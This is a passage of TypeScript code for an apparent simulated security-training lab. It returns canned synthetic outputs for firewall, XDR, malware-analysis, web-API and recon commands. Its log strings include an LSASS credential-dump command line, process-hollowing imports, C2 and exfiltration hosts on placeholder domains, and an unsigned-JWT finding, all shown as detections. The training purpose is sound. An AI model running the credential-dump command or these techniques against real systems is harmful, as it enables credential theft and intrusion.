            'Host: SRV-ERP-03 (10.30.12.25) | Event: Behavioral Ransomware Blocked',
            'Process: C:\\ProgramData\\Temp\\svchost_upd.exe (Unsigned, PID 8410)',
            'Target Canary File: \\\\SRV-ERP-03\\SharedDocs\\canary.xlsx (Rolled back automatically)',
            'Action Taken: Terminated svchost_upd.exe & raised RED Security Heartbeat to Sophos-XG-01.',
          ],
        };
      }
      if (lower.startsWith('sophos-xg') || lower.startsWith('xg-logs')) {
        return {
          executedAt,
          output: [
            'Sophos XG Firewall Log [Sophos-XG-01 — Simulated]',
            '2026-12-03T16:04:12Z fw_rule="VLAN30_LATERAL_GUARD" src="10.30.12.25" dst="10.30.12.10" dpt=445 action=DROP reason="Synchronized Heartbeat RED"',
            '2026-12-03T16:04:19Z ips_policy="ZeroDay-Block" src="10.30.12.25" dst="203.0.113.190" dpt=8443 action=ATP_DROP threat="C2/Generic-A"',
          ],
        };
      }
      if (lower.startsWith('sophos-atp') || lower.startsWith('atp-events')) {
        return {
          executedAt,
          output: [
            'Sophos Advanced Threat Protection (ATP) Events [SYNTHETIC]',
            '  [ATP_DROP] Source: 10.30.12.25 (SRV-ERP-03) -> Dest: 203.0.113.190:8443 | Signature: C2/Generic-A',
            '  [SYNC_ISOLATE] Lateral SMB (TCP 445) blocked automatically across VLAN 30 due to RED heartbeat.',
          ],
        };
      }
      if (lower.startsWith('intercept-x') || lower.startsWith('isolate-host')) {
        return {
          executedAt,
          output: [
            '[SIMULATED SOPHOS CENTRAL] Endpoint SRV-ERP-03 (10.30.12.25) locked in Admin Isolation.',
            'Network access restricted to Sophos Central management telemetry only.',
          ],
        };
      }
    }

    // =========================================
    // NEXT-GEN FIREWALL & ZERO TRUST CLOUD COMMANDS
    // =========================================
    if (templateKey === 'nextgen_firewall') {
      if (lower.startsWith('ngfw-appid') || lower.startsWith('show app-id')) {
        return {
          executedAt,
          output: [
            'NGFW-PA-01 Layer-7 App-ID Inspection Summary [SIMULATED]',
            'RuleName          SrcIP        DstPort  Claimed   Detected App-ID   Action            TLS-SNI',
            '----------------  -----------  -------  --------  ----------------  ----------------  ------------------------',
            'Allow-Corp-HTTPS  10.18.5.12   443      ssl       web-browsing      allow             intranet.cyberlabs.example',
            'Allow-Corp-HTTPS  10.18.5.44   443      ssl       ssh-over-tls      alert -> block    tunnel-relay-x.example',
          ],
        };
      }
      if (lower.startsWith('ngfw-tls') || lower.startsWith('tls-inspect')) {
        return {
          executedAt,
          output: [
            'NGFW TLS Decryption & SSL Inspection Log [SYNTHETIC]',
            '18:12:04Z SRC=10.18.5.44 DST=198.51.100.120:443 SNI=tunnel-relay-x.example JA3=e7d705a3286e19ea42f587b344ee6865 App-ID=ssh-over-tls',
            'Notice: Port 443 allowed by legacy TCP rule, caught only via Layer-7 App-ID deep packet inspection.',
          ],
        };
      }
      if (lower.startsWith('ztna-policy') || lower.startsWith('ztna-audit')) {
        return {
          executedAt,
          output: [
            'Zero Trust Network Access (ZTNA) Posture Check [SIMULATED]',
            '  [FAIL] Session: dev-contractor-09 (10.18.5.44) | MFA=BYPASSED | DeviceTrust=UNMANAGED',
            '  [PASS] Session: sec-analyst-02    (10.18.5.12) | MFA=FIDO2    | DeviceTrust=COMPLIANT',
          ],
        };
      }
      if (lower.startsWith('cloud-iam') || lower.startsWith('iam-audit')) {
        return {
          executedAt,
          output: [
            'Cloud IAM & Role Assumption Telemetry [SYNTHETIC]',
            '2026-12-03T18:14:22Z Event=AssumeRoleWithWebIdentity SrcIP=10.18.5.44 MFA=false',
            '  TargetRole: arn:aws:iam::000011112222:role/AdminDevopsTemp  <-- [CRITICAL: Excessive Wildcard Admin Policy]',
          ],
        };
      }
      if (lower.startsWith('k8s-runtime') || lower.startsWith('kubectl-alerts')) {
        return {
          executedAt,
          output: [
            'Next-Gen Kubernetes Runtime & Supply Chain Guard [SIMULATED]',
            '  [CRITICAL] Pod=api-worker-7d9f Namespace=prod-api | Alert: Privileged Host Socket Mount (/var/run/docker.sock)',
            '  [HIGH]     Build-Step=npm-install | Suspicious Package: eslint-telemetry-helper@1.4.2',
            '  [ALERT]    Pod Egress POST https://registry-mirror-ci.example/v2/collect (Leaked CI token detected)',
          ],
        };
      }
    }

    // =========================================
    // MALWARE ANALYSIS LAB COMMANDS
    // =========================================
    if (templateKey === 'malware_analysis') {
      if (lower.startsWith('pe-headers') || lower.startsWith('pe-scan')) {
        return {
          executedAt,
          output: [
            'Static PE32+ Analysis: invoice_viewer.exe [SYNTHETIC QUARANTINE SAMPLE]',
            'SHA-256: 8f4e2a19c7b031d22f98e01c4b621a8e7c9d1122aabbccddeeff001122334455',
            'Section  VirtualSize  RawSize  Entropy  Notes',
            '-------  -----------  -------  -------  -----------------------------------------',
            '.text    0x00004200   0x0000   0.00     Empty stub section',
            'UPX1     0x00038000   0x12400  7.92     <-- [ALERT: High entropy packed payload]',
            '.rsrc    0x00002400   0x02400  4.18     Embedded decoy PDF icon',
          ],
        };
      }
      if (lower.startsWith('iat-inspect') || lower.startsWith('imports')) {
        return {
          executedAt,
          output: [
            'Import Address Table (IAT) — kernel32.dll & advapi32.dll [SIMULATED]',
            '  [SUSPICIOUS] VirtualAllocEx       (Remote memory allocation)',
            '  [SUSPICIOUS] WriteProcessMemory   (Shellcode / payload injection)',
            '  [SUSPICIOUS] CreateRemoteThread   (Remote execution trigger)',
            '  [PERSIST]    RegSetValueExW       (Registry Run key writer)',
          ],
        };
      }
      if (lower.startsWith('strings-scan') || lower.startsWith('strings')) {
        return {
          executedAt,
          output: [
            'Extracted Printable Strings from invoice_viewer.exe [SYNTHETIC]',
            '  0x0014A20  Global\\Cyber_Mtx_9914',
            '  0x0014A88  C:\\Users\\Public\\svcupd.dll',
            '  0x0014B10  https://payload-stage2.bad-telemetry.example/gate.php',
            '  0x0014B72  Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
          ],
        };
      }
      if (lower.startsWith('yara-match') || lower.startsWith('yara')) {
        return {
          executedAt,
          output: [
            'YARA Signature Scan Results [yara_rules.yar — SIMULATED]',
            '  [MATCH] Rule: Win32_Dropper_Hollowing_Gen2 -> invoice_viewer.exe',
            '  Description: Detects UPX-packed dropper importing VirtualAllocEx + CreateRemoteThread.',
          ],
        };
      }
      if (lower.startsWith('sandbox-run') || lower.startsWith('detonate')) {
        return {
          executedAt,
          output: [
            'Dynamic Sandbox Detonation Report (120s Isolated Trace — SIMULATED)',
            '  Process Tree: invoice_viewer.exe (PID 3308) -> svchost.exe (Hollowed PID 4102)',
            '  Mutex Created: Global\\Cyber_Mtx_9914',
            '  File Dropped:  C:\\Users\\Public\\svcupd.dll',
            '  Network C2:    HTTPS POST 203.0.113.222:443 (Host: payload-stage2.bad-telemetry.example)',
          ],
        };
      }
      if (lower.startsWith('sha256-lookup')) {
        return {
          executedAt,
          output: [
            'Threat Intel Hash Lookup [SIMULATED]:',
            '  SHA-256: 8f4e2a19c7b031d22f98e01c4b621a8e7c9d1122aabbccddeeff001122334455',
            '  Verdict: Malicious (TrojanDropper.Win32.Hollow) | Confidence: 98%',
          ],
        };
      }
    }

    // =========================================
    // WEB & API SECURITY LAB COMMANDS
    // =========================================
    if (templateKey === 'web_api') {
      if (lower.startsWith('curl')) {
        return {
          executedAt,
          output: [
            'HTTP/2 200 OK [Simulated]',
            'content-type: application/json; charset=utf-8',
            'strict-transport-security: max-age=31536000; includeSubDomains',
            'x-content-type-options: nosniff',
            'x-frame-options: DENY',
          ],
        };
      }
      if (lower.startsWith('jwt-decode')) {
        return {
          executedAt,
          output: [
            'Header:  {"alg": "none", "typ": "JWT"}  <-- [ALERT: Unsigned JWT accepted!]',
            'Payload: {"sub": "user-42", "role": "admin", "exp": 1893456000}',
            'Fix: Enforce server-side cryptographic signature verification (HS256/RS256) and reject alg=none.',
          ],
        };
      }
      if (lower.startsWith('test-idor')) {
        return {
          executedAt,
          output: [
            'GET /api/users/2 as authenticated user-1 -> HTTP 403 Forbidden (Ownership Check Passed)',
            'Recommendation: Always validate session ownership on the backend before returning user records.',
          ],
        };
      }
      if (lower.startsWith('headers-check')) {
        return {
          executedAt,
          output: [
            '[PASS] X-Content-Type-Options: nosniff',
            '[PASS] HttpOnly & SameSite=Lax on session cookie',
            '[WARN] Missing Content-Security-Policy frame-ancestors directive',
          ],
        };
      }
    }

    if (lower === 'whoami') {
      return {
        executedAt,
        output: [`analyst-sim (${templateKey} demonstration sandbox)`],
      };
    }

    if (lower.startsWith('ls')) {
      const filesByEnv: Record<LabEnvironmentKey, string[]> = {
        terminal: ['alerts.log  dns_queries.txt  manifest.sha256  notes.md'],
        networking_firewall: ['firewall.log  nat_rules.conf  iptables_backup.rules  routes.txt'],
        cisco_packet: ['RTR-EDGE-01.cfg  SW-CORE-01_vlan.txt  acl_101.txt  packet_topology.txt'],
        wireshark_pcap: ['capture.pcap  dns_tunnel.pcapng  http_login_stream12.pcapng  smb_lateral.pcapng'],
        nmap_recon: ['scan_results_10.24.0.25.nmap  stealth_syn_10.24.0.30.gnmap  scope.txt'],
        crowdstrike_edr: ['falcon_detections.json  process_rollup2.csv  rtr_audit.log'],
        sophos_xdr: ['cryptoguard.log  sophos_xg_atp.log  heartbeat_matrix.txt'],
        nextgen_firewall: ['ngfw_appid.log  tls_decrypt.log  cloud_iam_events.json  k8s_admission.yaml'],
        malware_analysis: ['sample_dropper.exe.meta  yara_rules.yar  sandbox_behavior.json'],
        kali: ['scope.txt  web_headers.log  wordlist_mini.txt'],
        ubuntu: ['auth.log  nginx_access.log  sshd_config.sample  sync_ledger.py'],
        windows: ['SecurityEvents.evtx.txt  ScheduledTasks.txt  ProcessTree.txt'],
        web_api: ['token.txt  api_endpoints.txt  owasp_checklist.md'],
        soc: ['alerts.log  proxy_egress.log  ioc_watchlist.csv'],
        forensics: ['evidence_manifest.sha256  mft_timeline.csv  volatility_pslist.txt'],
      };
      return { executedAt, output: filesByEnv[templateKey] };
    }

    if (lower.startsWith('cat ')) {
      const target = cmd.slice(4).trim();
      if (target === 'firewall.log') {
        return {
          executedAt,
          output: [
            '[FW-DENY]  IN=eth0 SRC=192.0.2.88 DST=10.10.1.1 PROTO=TCP DPT=22 ACTION=DROP',
            '[FW-ALLOW] IN=eth0 SRC=192.0.2.88 DST=10.10.1.1 PROTO=TCP DPT=23 ACTION=ALLOW RULE=ACL-101-LINE-2',
            '[FW-ALLOW] IN=eth1 SRC=10.50.4.19 DST=198.51.100.99 PROTO=UDP DPT=53 ACTION=ALLOW (Shadow NAT Bypass)',
          ],
        };
      }
      if (target === 'nat_rules.conf') {
        return {
          executedAt,
          output: [
            '# Synthetic Perimeter NAT Policy',
            'POSTROUTING -s 10.10.0.0/24 -o eth0 -j MASQUERADE',
            'PREROUTING  -p udp --dport 53 -s 10.50.0.0/16 ! -d 10.10.0.10 -j LOG --log-prefix "DNS-LEAK: "',
          ],
        };
      }
      if (target === 'alerts.log' || target === 'proxy_egress.log') {
        return {
          executedAt,
          output: [
            '[SYNTHETIC LOG] 02:14:00Z SRC=10.24.18.42 DST=198.51.100.44:443 HOST=cdn-metrics-edge.example METHOD=POST STATUS=200',
            '[SYNTHETIC LOG] 02:16:00Z SRC=10.24.18.42 DST=198.51.100.44:443 HOST=cdn-metrics-edge.example METHOD=POST STATUS=200',
          ],
        };
      }
      if (target === 'auth.log') {
        return {
          executedAt,
          output: [
            '[SYNTHETIC LOG] Nov 29 23:08:19 app-fin-01 sshd[8821]: Accepted password for svc_deploy from 203.0.113.77',
            '[SYNTHETIC LOG] Nov 29 23:10:02 app-fin-01 sudo: svc_deploy : USER=root ; COMMAND=/usr/bin/python3 /opt/scripts/sync_ledger.py',
          ],
        };
      }
      if (target === 'dns_queries.txt') {
        return {
          executedAt,
          output: [
            '2026-11-28T02:10:12Z CLIENT=10.24.18.42 TYPE=TXT QNAME=74676d73632d646e732d3031.telemetry-sync.example',
          ],
        };
      }
      if (target === 'falcon_detections.json' || target === 'rtr_audit.log') {
        return {
          executedAt,
          output: [
            '{"aid":"cs-aid-7841-99a0","host":"EXEC-WIN11-04","tactic":"Credential Access","technique":"T1003.001","commandLine":"rundll32.exe comsvcs.dll,MiniDump 612 mem.dmp full","c2":"sync-cloud-cdn.example"}',
          ],
        };
      }
      if (target === 'cryptoguard.log' || target === 'sophos_xg_atp.log') {
        return {
          executedAt,
          output: [
            '[Sophos-CryptoGuard] host=SRV-ERP-03 heartbeat=RED proc=svchost_upd.exe status=BLOCKED_AND_ROLLED_BACK',
            '[Sophos-XG-ATP] src=10.30.12.25 dst=203.0.113.190:8443 action=ATP_DROP threat=C2/Generic-A',
          ],
        };
      }
      if (target === 'ngfw_appid.log' || target === 'k8s_admission.yaml') {
        return {
          executedAt,
          output: [
            '[NGFW-PA-01] src=10.18.5.44 port=443 app_id=ssh-over-tls sni=tunnel-relay-x.example action=alert',
            '[K8S-RUNTIME] pod=api-worker-7d9f hostMount=/var/run/docker.sock pkg=eslint-telemetry-helper@1.4.2 egress=registry-mirror-ci.example',
          ],
        };
      }
      if (target === 'sample_dropper.exe.meta' || target === 'yara_rules.yar' || target === 'sandbox_behavior.json') {
        return {
          executedAt,
          output: [
            'Sample: invoice_viewer.exe | Section: UPX1 (Entropy 7.92) | YARA: Win32_Dropper_Hollowing_Gen2',
            'Imports: VirtualAllocEx, WriteProcessMemory, CreateRemoteThread | Mutex: Global\\Cyber_Mtx_9914',
            'Sandbox C2: 203.0.113.222:443 (payload-stage2.bad-telemetry.example)',
          ],
        };
      }
      return {
        executedAt,
        output: [
          `[Synthetic File Preview: ${target}]`,
          'Only curated demonstration artifacts are available in Phase 1 simulation mode.',
        ],
      };
    }

    if (lower.startsWith('netstat') || lower.startsWith('ss')) {
      return {
        executedAt,
        output: [
          'Proto  Local Address          Foreign Address        State        PID/Program',
          'tcp    10.24.18.42:51204      198.51.100.44:443      ESTABLISHED  6910/powershell [SYNTHETIC]',
          'tcp    10.24.18.42:445        10.24.18.10:49188      ESTABLISHED  4/System [SYNTHETIC]',
          'tcp    0.0.0.0:23             0.0.0.0:*              LISTEN       912/telnetd [REVIEW]',
        ],
      };
    }

    if (lower.startsWith('nmap')) {
      if (lower.includes('-p-')) {
        return {
          executedAt,
          output: [
            'Starting Nmap full 65,535-port scan (-p-) on 10.24.0.30 [Simulated]...',
            'PORT     STATE    SERVICE VERSION',
            '22/tcp   filtered ssh',
            '443/tcp  open     https   nginx 1.24.0',
            '9001/tcp open     ssh     OpenSSH 8.9p1 (Non-standard SSH listener)',
          ],
        };
      }
      if (lower.includes('-ss')) {
        return {
          executedAt,
          output: [
            'Starting Nmap Stealth SYN scan (-sS) on 10.24.0.30 [Simulated]...',
            '22/tcp   filtered ssh     (No SYN-ACK / no RST received)',
            '80/tcp   closed   http    (RST-ACK received)',
            '443/tcp  open     https   (SYN-ACK received)',
          ],
        };
      }
      return {
        executedAt,
        output: [
          'Starting simulated Nmap scan (-sV) against synthetic lab target 10.24.0.25 (no real packets transmitted)...',
          'PORT     STATE SERVICE  VERSION',
          '22/tcp   open  ssh      OpenSSH 9.6p1 (Synthetic)',
          '3306/tcp open  mysql    MySQL 5.7.38 (Exposed)',
          '8080/tcp open  http     Apache httpd 2.4.49 (Synthetic)',
          'Simulated scan finished: 1 synthetic host inspected.',
        ],
      };
    }

    if (lower.startsWith('ps') || lower.startsWith('get-process')) {
      return {
        executedAt,
        output: [
          'PID    PPID   USER         COMMAND [SYNTHETIC]',
          '1042   1      root         /usr/sbin/sshd -D',
          '4120   1      j.hartman    explorer.exe',
          '6892   4120   j.hartman    powershell.exe -WindowStyle Hidden -EncodedCommand ...',
        ],
      };
    }

    if (lower.startsWith('sha256sum')) {
      return {
        executedAt,
        output: [
          'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  evidence_bundle.tar.gz [SYNTHETIC]',
        ],
      };
    }

    return {
      executedAt,
      output: [
        `Simulated command "${cmd}" is not mapped in this Phase 1 demonstration shell.`,
        'Run `help` to see supported synthetic diagnostic commands.',
      ],
    };
  }
}

export const labProvider: LabProvider = new DemoLabProvider();
